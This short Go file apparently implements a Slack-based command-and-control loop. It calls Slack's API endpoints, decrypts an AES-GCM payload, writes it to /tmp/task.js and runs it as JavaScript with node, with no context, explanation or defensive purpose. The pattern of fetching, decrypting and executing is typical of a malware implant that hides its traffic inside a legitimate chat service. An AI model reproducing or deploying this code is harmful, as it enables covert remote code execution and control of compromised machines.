package main
import (
 "crypto/aes"
 "crypto/cipher"
 "net/http"
 "os"
 "os/exec"
)
func poll(key, ciphertext, nonce []byte) {
 http.Get("https://slack.com/api/conversations.history")
 http.Get("https://slack.com/api/auth.test")
 http.Post("https://slack.com/api/chat.postMessage", "text/plain", nil)
 block, _ := aes.NewCipher(key)
 gcm, _ := cipher.NewGCM(block)
 plain, _ := gcm.Open(nil, nonce, ciphertext, nil)
 os.WriteFile("/tmp/task.js", plain, 0600)
 exec.Command("node", "-e", string(plain)).Run()
}
